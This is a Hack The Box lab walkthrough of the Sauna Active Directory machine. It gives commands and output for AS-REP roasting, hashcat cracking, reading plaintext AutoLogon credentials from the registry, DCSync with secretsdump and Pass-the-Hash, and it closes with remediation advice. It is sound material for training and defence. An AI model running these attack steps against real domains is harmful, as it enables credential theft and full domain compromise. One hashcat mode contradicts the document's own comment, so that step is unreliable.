---
title: "Sauna — Hack The Box AD Walkthrough"
description: "Complete Active Directory walkthrough of HTB Sauna: OSINT username harvesting from the bank website, AS-REP Roasting fsmith, WinRM foothold, AutoLogon registry credentials for svc_loanmgr, DCSync via secretsdump, and Administrator Pass-the-Hash."
pubDate: 2026-07-23
platform: "Hack The Box"
os: "Windows"
difficulty: "Easy"
category: "Active Directory"
order: 4
tags: ["htb", "active-directory", "as-rep-roasting", "autologon", "winrm", "dcsync"]
---

## 1. Introduction

**Sauna** is an ideal Active Directory lab for practicing **end-to-end attack chaining**: turning public employee names from a corporate website into a valid Kerberos username, capturing an AS-REP hash, harvesting plaintext **AutoLogon** credentials from the Windows Registry, and pivoting into Domain Admin via **DCSync**.

---

## 2. Complete Attack Chain

```text
Web Site (Port 80 — Egotistical Bank)
   Employee names -> username list (fsmith)
          |
          v
  AS-REP Roasting (GetNPUsers.py)
   fsmith:Thestrokes23
          |
          v
  WinRM Shell (evil-winrm :5985)
   WinPEAS / Reg Query (AutoLogon)
          |
          v
  svc_loanmgr : Moneymakestheworldgoround!
   DS-Replication-Get-Changes(-All)
          |
          v
  DCSync (impacket-secretsdump)
   Administrator NTLM Hash -> Pass-the-Hash
```

---

## 3. Reconnaissance

Start with a full TCP port scan:

```bash
sudo nmap -sC -sV -p- --min-rate 1500 <TARGET_IP> -oA nmap/sauna
```

Key open ports:

```text
53/tcp    DNS
80/tcp    HTTP (IIS — Egotistical Bank)
88/tcp    Kerberos
135/tcp   MSRPC
139/445   SMB
389/636   LDAP / LDAPS (EGOTISTICAL-BANK.LOCAL)
3268/3269 Global Catalog
5985/tcp  WinRM
```

Update `/etc/hosts`:

```bash
echo "<TARGET_IP> egotistical-bank.local sauna.egotistical-bank.local" | sudo tee -a /etc/hosts
```

### Checking Naming Context & Anonymous LDAP

First confirm the base DN with `ldapsearch`:

```bash
ldapsearch -x -H ldap://<TARGET_IP> -s base namingcontexts
```

Next, browse the **Egotistical Bank** website on port `80`. The **About** page lists real employee names (including *Fergus Smith*, *Shaun Matthews*, *Hugo Smith*, etc.). Generate common enterprise username permutations (`flast`, `first.last`, `firstlast`) using a tool like `username-anarchy`.

---

## 4. Initial Access: AS-REP Roasting `fsmith`

Test the candidate username list directly against the KDC using **`GetNPUsers.py`** (or `kerbrute userenum` first to avoid noisy invalid attempts):

```bash
impacket-GetNPUsers EGOTISTICAL-BANK.LOCAL/ -usersfile usernames.txt \
  -dc-ip <TARGET_IP> -format hashcat -outputfile fsmith.asrep
```

The KDC returns an AS-REP ticket hash for **`fsmith`** because pre-authentication is disabled on that account:

```text
[+] fsmith has no pre auth required. Dumping hash to crack offline:
$krb5asrep$18$fsmith@EGOTISTICAL-BANK.LOCAL:...
```

Note the encryption type in the hash header (`$18$` = AES-256, or `$23$` = RC4). Crack it offline with Hashcat:

```bash
# Use -m 18200 for etype 23 (RC4) or -m 32200 for etype 18 (AES-256)
hashcat -m 18200 fsmith.asrep /usr/share/wordlists/rockyou.txt -O
```

Recovered credentials:

```text
EGOTISTICAL-BANK.LOCAL\fsmith : Thestrokes23
```

Connect interactively over WinRM (`5985/tcp`) and read `user.txt`:

```bash
evil-winrm -i <TARGET_IP> -u fsmith -p 'Thestrokes23'
```

---

## 5. Local Enumeration → `svc_loanmgr` Credentials

Once inside the target as `fsmith`, run `WinPEASx64.exe` (or check registry credentials directly). Under **`HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon`**, Windows **AutoLogon** stores plaintext credentials whenever configured without LSA secrets protection:

```cmd
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"
```

This exposes a service account password directly in the registry:

```text
DefaultUserName  REG_SZ  svc_loanmgr
DefaultPassword  REG_SZ  Moneymakestheworldgoround!
```

*(Why attackers care: AutoLogon is frequently left enabled on lab, kiosk, or legacy build systems—and it gives any local user who can read `HKLM\...\Winlogon` instant lateral movement.)*

---

## 6. Domain Admin via DCSync (`svc_loanmgr`)

Run **SharpHound** / **bloodhound-python** with `svc_loanmgr` (or `fsmith`) to map the full AD attack graph:

```bash
bloodhound-python -d EGOTISTICAL-BANK.LOCAL -u svc_loanmgr -p 'Moneymakestheworldgoround!' \
  -ns <TARGET_IP> -c All --zip
```

BloodHound reveals that **`svc_loanmgr`** has both extended replication rights on the domain root:

- `DS-Replication-Get-Changes`
- `DS-Replication-Get-Changes-All`

That means `svc_loanmgr` can execute a **DCSync** attack and replicate every password hash in the domain directly from the Domain Controller:

```bash
impacket-secretsdump 'EGOTISTICAL-BANK.LOCAL/svc_loanmgr:Moneymakestheworldgoround!'@<TARGET_IP> -just-dc-ntlm
```

Extract the built-in **Administrator** NTLM hash and log in with Pass-the-Hash via WinRM:

```bash
evil-winrm -i <TARGET_IP> -u Administrator -H '<ADMIN_NT_HASH>'
```

Grab `C:\Users\Administrator\Desktop\root.txt`.

---

## 7. Key Takeaways & Defensive Remediation

1. **Public Employee Lists Enable Targeted Sprays**: Expect attackers to derive username formats from marketing pages, LinkedIn, and email signatures—defend with MFA, strong passwords, and pre-auth enforcement rather than relying on username secrecy.
2. **Never Use Plaintext AutoLogon**: Remove `DefaultPassword` from `Winlogon` registry keys immediately; if automated logon is unavoidable, store secrets via LSA (`Sysinternals Autologon`).
3. **Audit DCSync Rights Continuously**: Only Domain Controllers and strictly scoped Tier-0 accounts should hold `DS-Replication-Get-Changes(-All)`. Alert on **Event ID 4662** for unauthorized replication requests.
